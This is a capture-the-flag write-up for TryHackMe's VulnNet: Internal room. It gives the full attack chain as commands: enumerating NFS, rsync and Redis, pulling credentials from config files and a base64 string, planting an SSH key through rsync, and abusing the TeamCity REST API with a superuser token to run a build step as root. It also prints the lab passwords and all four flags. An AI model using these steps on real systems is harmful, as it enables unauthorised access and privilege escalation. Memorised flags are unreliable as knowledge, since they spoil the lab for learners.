# VulnNet: Internal — TryHackMe Writeup

**Challenge:** VulnNet: Internal  
**Category:** Linux  
**Difficulty:** Easy/Medium  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/vulnnetinternal](https://tryhackme.com/room/vulnnetinternal)  
**Target OS:** Linux (Ubuntu 20.04)  
**Solver:** zham

**Flags:**
- Services Flag: `THM{0a09d51e488f5fa105d8d866a497440a}`
- Internal Flag: `THM{ff8e518addbbddb74531a724236a8221}`
- User Flag: `THM{da7c20696831f253e0afaca8b83c07ab}`
- Root Flag: `THM{e8996faea46df09dba5676dd271c60bd}`

---

## Description

VulnNet Entertainment set up internal services for business purposes. Your task is to perform a penetration test and report your findings by submitting the correct flags.

There are 4 flags to find:
- `services.txt` — services flag
- `internal flag` — stored in Redis
- `user.txt` — user flag
- `root.txt` — root flag

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `showmount`, `smbclient`, `rsync`, `redis-cli`, `sshpass`, `ssh`, `python3`, `wget`

---

## Step 1: Connect to TryHackMe VPN

Before doing anything, you must connect to the TryHackMe VPN or you won't be able to reach the target.

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Scan the Target (Nmap)

Replace `TARGET_IP` with your machine's IP from TryHackMe.

```bash
nmap -sV -sC 10.48.153.217
```

**Expected output (important ports):**
```
22/tcp   open  ssh         OpenSSH 8.2p1
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
873/tcp  open  rsync
2049/tcp open  nfs         3-4
9090/tcp filtered zeus-admin
```

**What we found:**
- NFS share (port 2049) — mount and explore files
- Rsync (port 873) — file sync service
- SMB (port 445) — file shares
- SSH (port 22) — remote access

---

## Step 3: Enumerate All Services

Run all 3 commands to see what's available:

```bash
# Check NFS shares
showmount -e 10.48.153.217

# Check Rsync
rsync rsync://10.48.153.217/

# Check SMB
smbclient -L //10.48.153.217 -N
```

**Results:**
- NFS exports: `/opt/conf`
- Rsync module: `files` (needs password)
- SMB shares: `shares` (VulnNet Business Shares)

---

## Step 4: Mount NFS Share

```bash
mkdir /tmp/nfs
sudo mount -t nfs 10.48.153.217:/opt/conf /tmp/nfs
ls /tmp/nfs
```

**You'll see folders like:** `hp  init  opt  profile.d  redis  vim  wildmidi`

---

## Step 5: Find Redis Password from NFS

The Redis config file contains the password:

```bash
grep -i "requirepass" /tmp/nfs/redis/redis.conf
```

**Result:**
```
requirepass "B65Hx562F@ggAZ@F"
```

✅ **Redis password found:** `B65Hx562F@ggAZ@F`

---

## Step 6: Connect to Redis and Get Internal Flag

```bash
redis-cli -h 10.48.153.217 -a "B65Hx562F@ggAZ@F"
```

Inside the Redis CLI, type:
```
keys *
```

You'll see:
```
1) "authlist"
2) "int"
3) "tmp"
4) "marketlist"
5) "internal flag"
```

Get the internal flag:
```
get "internal flag"
```

**Result:**
```
THM{ff8e518addbbddb74531a724236a8221}
```

✅ **FLAG 2 (Internal Flag): `THM{ff8e518addbbddb74531a724236a8221}`**

---

## Step 7: Decode Rsync Credentials from Redis

The `authlist` key contains base64-encoded rsync credentials:

```
lrange authlist 0 -1
```

Copy the base64 string and decode it in a new terminal:

```bash
echo "QXV0aG9yaXphdGlvbiBmb3IgcnN5bmM6Ly9yc3luYy1jb25uZWN0QDEyNy4wLjAuMSB3aXRoIHBhc3N3b3JkIEhjZzNIUDY3QFRXQEJjNzJ2Cg==" | base64 -d
```

**Result:**
```
Authorization for rsync://rsync-connect@127.0.0.1 with password Hcg3HP67@TW@Bc72v
```

✅ **Rsync credentials found:**
- Username: `rsync-connect`
- Password: `Hcg3HP67@TW@Bc72v`

---

## Step 8: Access Rsync and Find Flags

List files available via rsync:

```bash
rsync rsync://rsync-connect@10.48.153.217/files/
```
Password: `Hcg3HP67@TW@Bc72v`

**Result shows 3 user directories:** `ssm-user`, `sys-internal`, `ubuntu`

Explore sys-internal:
```bash
rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/
```

Download user.txt:
```bash
rsync rsync://rsync-connect@10.48.153.217/files/sys-internal/user.txt /tmp/user.txt
cat /tmp/user.txt
```

**Result:**
```
THM{da7c20696831f253e0afaca8b83c07ab}
```

✅ **FLAG 3 (User Flag): `THM{da7c20696831f253e0afaca8b83c07ab}`**

---

## Step 9: Upload SSH Key for Shell Access

Generate a new SSH key pair:

```bash
ssh-keygen -t rsa -f /tmp/id_rsa -N ""
cp /tmp/id_rsa.pub /tmp/authorized_keys
```

Upload the public key to the target via rsync:

```bash
sshpass -p 'Hcg3HP67@TW@Bc72v' rsync -av /tmp/authorized_keys rsync://rsync-connect@10.48.153.217/files/sys-internal/.ssh/
```

Now SSH into the machine:

```bash
ssh -i /tmp/id_rsa -L 8111:localhost:8111 sys-internal@10.48.153.217
```

> The `-L 8111:localhost:8111` creates a tunnel to access TeamCity later.

Type `yes` if asked about host authenticity.

---

## Step 10: Find Services Flag

Once inside the SSH shell:

```bash
find / -name "services.txt" 2>/dev/null
```

**Result:** `/opt/shares/temp/services.txt`

```bash
cat /opt/shares/temp/services.txt
```

**Result:**
```
THM{0a09d51e488f5fa105d8d866a497440a}
```

✅ **FLAG 1 (Services Flag): `THM{0a09d51e488f5fa105d8d866a497440a}`**

---

## Step 11: Privilege Escalation via TeamCity

Check running processes:

```bash
ps aux | grep -i teamcity
```

TeamCity is running as **root**! Find the SuperUser token:

```bash
grep "Super user authentication token" /TeamCity/logs/catalina.out | tail -1
```

**Result:**
```
[TeamCity] Super user authentication token: 4362134429413687970
```

---

## Step 12: Use TeamCity API to Read root.txt

Still inside the SSH session, create the project XML file:

```bash
cat > /tmp/proj.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<newProjectDescription name="exploit" id="exploit">
  <parentProject locator="id:_Root"/>
</newProjectDescription>
EOF
```

Create the project via API:

```bash
wget -q --user="" --password="4362134429413687970" --header="Content-Type:application/xml" --post-file="/tmp/proj.xml" "http://localhost:8111/app/rest/projects" -O /tmp/p.txt; cat /tmp/p.txt
```

Create the build type XML file:

```bash
cat > /tmp/bt.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<buildType name="getroot" id="getroot">
  <project id="exploit"/>
  <steps>
    <step type="simpleRunner">
      <properties>
        <property name="script.content" value="cat /root/root.txt > /tmp/root.txt; chmod 777 /tmp/root.txt"/>
        <property name="use.custom.script" value="true"/>
      </properties>
    </step>
  </steps>
</buildType>
EOF
```

Create the build type via API:

```bash
wget -q --user="" --password="4362134429413687970" --header="Content-Type:application/xml" --post-file="/tmp/bt.xml" "http://localhost:8111/app/rest/buildTypes" -O /tmp/bt.txt; cat /tmp/bt.txt
```

Create the run XML and trigger the build:

```bash
cat > /tmp/run.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<build><buildType id="getroot"/></build>
EOF

wget -q --user="" --password="4362134429413687970" --header="Content-Type:application/xml" --post-file="/tmp/run.xml" "http://localhost:8111/app/rest/buildQueue" -O /tmp/run.txt; cat /tmp/run.txt
```

Wait 10 seconds for the build to execute, then:

```bash
cat /tmp/root.txt
```

**Result:**
```
THM{e8996faea46df09dba5676dd271c60bd}
```

✅ **FLAG 4 (Root Flag): `THM{e8996faea46df09dba5676dd271c60bd}`**

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Services Flag | `/opt/shares/temp/services.txt` | `THM{0a09d51e488f5fa105d8d866a497440a}` |
| Internal Flag | Redis key `internal flag` | `THM{ff8e518addbbddb74531a724236a8221}` |
| User Flag | `/home/sys-internal/user.txt` | `THM{da7c20696831f253e0afaca8b83c07ab}` |
| Root Flag | `/root/root.txt` | `THM{e8996faea46df09dba5676dd271c60bd}` |

---

## Attack Chain Summary

```
Nmap scan
   ↓
NFS mount (/opt/conf)
   ↓
Redis config → Redis password (B65Hx562F@ggAZ@F)
   ↓
Redis login → internal flag + authlist (base64)
   ↓
base64 decode → rsync credentials (Hcg3HP67@TW@Bc72v)
   ↓
Rsync access → user.txt + upload SSH key
   ↓
SSH login (sys-internal) → services.txt
   ↓
TeamCity running as root → SuperUser token
   ↓
TeamCity API → create build → execute command as root → root.txt
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `showmount` | List NFS exports |
| `smbclient` | List SMB shares |
| `rsync` | Access rsync shares and upload SSH key |
| `redis-cli` | Connect to Redis and dump keys |
| `base64 -d` | Decode base64-encoded rsync credentials |
| `sshpass` | Provide rsync password non-interactively |
| `ssh -L` | SSH with port forwarding tunnel for TeamCity |
| `wget` | Interact with TeamCity REST API |
| `python3` | Scripting API calls |

---

## Key Takeaways

1. **Always enumerate all services** — NFS, SMB, Rsync, Redis are often misconfigured
2. **Config files leak credentials** — always check `/etc/redis/redis.conf` or mounted NFS configs
3. **Redis stores sensitive data** — always run `keys *` to dump everything
4. **Base64 is not encryption** — always try decoding suspicious-looking strings
5. **Rsync can be abused** — you can upload files (like SSH keys) if write access exists
6. **TeamCity runs as root** — its build system can execute arbitrary commands
7. **SSH tunneling** — use `-L port:localhost:port` to access internal services
8. **Always save credentials as you find them** — you'll need them in later steps

---

## If the Machine Resets (Quick Recovery)

If the machine expires and you get a new IP, run these in order:

```bash
# 1. Reconnect VPN
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn

# 2. Recreate SSH key (in new terminal)
ssh-keygen -t rsa -f /tmp/id_rsa -N "" && cp /tmp/id_rsa.pub /tmp/authorized_keys

# 3. Re-upload SSH key
sshpass -p 'Hcg3HP67@TW@Bc72v' rsync -av /tmp/authorized_keys rsync://rsync-connect@NEW_IP/files/sys-internal/.ssh/

# 4. SSH with tunnel
ssh -i /tmp/id_rsa -L 8111:localhost:8111 sys-internal@NEW_IP

# 5. Get new TeamCity token (inside SSH)
grep "Super user authentication token" /TeamCity/logs/catalina.out | tail -1
```
